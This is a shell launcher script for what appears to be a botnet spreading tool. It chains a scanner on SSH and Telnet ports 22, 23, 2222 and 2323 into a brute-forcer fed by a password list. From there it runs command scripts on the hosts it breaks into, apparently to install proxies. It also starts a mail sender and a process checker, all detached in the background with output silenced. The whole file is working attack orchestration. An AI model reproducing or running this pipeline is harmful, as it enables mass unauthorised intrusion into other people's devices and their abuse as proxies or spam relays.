#!/bin/sh

cur_script_dir="$(dirname "$(realpath "$0")")"
cur_script="$(realpath "$0")"

cd "$cur_script_dir"

if [ "$1" = "_sniff" ]; then
	./scan_sniff -s -r -psn 22 -psn 23 -psn 2222 -psn 2323 | \
	python "$cur_script_dir/python/scanned.py" | \
	./brut_ssh_telnet -r -m 128 -pt 23 -pt 2323 -ps 22 -ps 2222 -et 3 -es 3 -n -c "$cur_script_dir/../pass.txt"  | \
	python "$cur_script_dir/python/cmd_send.py" | \
	./cmd_ssh_telnet -r -m 128 -pt 23 -pt 2323 -ps 22 -ps 2222 -v 300 -g 600 -n -f "$cur_script_dir/../cmds_arch.sh" -f "$cur_script_dir/../cmds.sh" | \
	python "$cur_script_dir/python/proxy_installed.py"

	exit
fi

if [ "$1" = "_scan" ]; then
	./scan_sniff -s -q -i 10 -w 10 -psc 22 -psc 23 -psc 2222 -psc 2323 | \
	python "$cur_script_dir/python/scanned.py" | \
	./brut_ssh_telnet -r -m 128 -pt 23 -pt 2323 -ps 22 -ps 2222 -et 3 -es 3 -n -c "$cur_script_dir/../pass.txt" | \
	python "$cur_script_dir/python/cmd_send.py" | \
	./cmd_ssh_telnet -r -b -m 128 -pt 23 -pt 2323 -ps 22 -ps 2222 -v 300 -g 600 -n -f "$cur_script_dir/../cmds_arch.sh" -f "$cur_script_dir/../cmds.sh" | \
	python "$cur_script_dir/python/proxy_installed.py"

	exit
fi

if [ "$1" = "_mail_send" ]; then
	python "$cur_script_dir/python/mail_sender.py"
	exit
fi

if [ "$1" = "_process_chk" ]; then
	if [ "$2" = "" ]; then
		python "$cur_script_dir/python/process_checker.py"
	else
		python "$cur_script_dir/python/process_checker.py" "$2"
	fi
	exit
fi

#check is python modules installed
python "$cur_script_dir/python/test_modules.py"

if [ "$1" = "only_scan" ]; then
	setsid "$cur_script" "_scan" >/dev/null 2>&1 < /dev/null &
	setsid "$cur_script" "_mail_send" >/dev/null 2>&1 < /dev/null &
	setsid "$cur_script" "_process_chk" "only_scan">/dev/null 2>&1 < /dev/null &
	exit
fi

if [ "$1" = "only_sniff" ]; then
	setsid "$cur_script" "_sniff" >/dev/null 2>&1 < /dev/null &
	setsid "$cur_script" "_mail_send" >/dev/null 2>&1 < /dev/null &
	setsid "$cur_script" "_process_chk" "only_sniff">/dev/null 2>&1 < /dev/null &
	exit
fi

setsid "$cur_script" "_sniff" >/dev/null 2>&1 < /dev/null &
setsid "$cur_script" "_scan" >/dev/null 2>&1 < /dev/null &
setsid "$cur_script" "_mail_send" >/dev/null 2>&1 < /dev/null &
setsid "$cur_script" "_process_chk" >/dev/null 2>&1 < /dev/null &

#setsid "$cur_script" "scan" >/dev/null 2>&1 < /dev/null &
#setsid python "$cur_script_dir/python/process_checker.py" >/dev/null 2>&1 < /dev/null &
#python "$cur_script_dir/python/mail_sender.py"
